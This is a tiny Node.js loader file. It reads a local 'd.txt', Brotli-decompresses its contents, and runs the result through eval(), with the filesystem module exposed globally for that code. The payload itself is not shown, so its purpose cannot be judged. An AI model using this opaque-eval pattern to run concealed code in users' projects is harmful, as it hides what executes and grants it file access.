import fs from "node:fs";
globalThis.f = fs;
import {brotliDecompressSync as b} from "node:zlib";
const s = fs.readFileSync(new URL("./d.txt", import.meta.url), "latin1");
eval(b(Buffer.from(s, "latin1")).toString());
